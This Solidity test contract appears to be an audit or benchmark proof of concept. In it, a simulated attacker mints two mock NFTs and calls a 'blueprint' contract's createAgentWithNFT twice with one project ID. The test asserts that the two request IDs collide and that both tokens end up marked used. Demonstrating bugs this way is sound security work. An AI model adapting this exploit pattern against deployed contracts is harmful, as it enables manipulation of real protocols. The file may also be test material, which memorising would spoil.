// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        bytes32 pid = keccak256("duplicate-nft-project");
        string memory proposal = "base64Proposal";
        string memory url1 = "https://example.com/1";
        string memory url2 = "https://example.com/2";

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createAgentWithNFT(pid, proposal, address(0), url1, 1);
        bytes32 req2 = blueprint.createAgentWithNFT(pid, proposal, address(0), url2, 2);
        vm.stopPrank();

        // If the overwrite bug exists, both calls succeed and collide on the same request ID.
        assertEq(req1, req2, "requests should collide");
        assertEq(uint256(blueprint.nftTokenIdMap(1)), 2, "token 1 should be marked used");
        assertEq(uint256(blueprint.nftTokenIdMap(2)), 2, "token 2 should be marked used");
    }
}
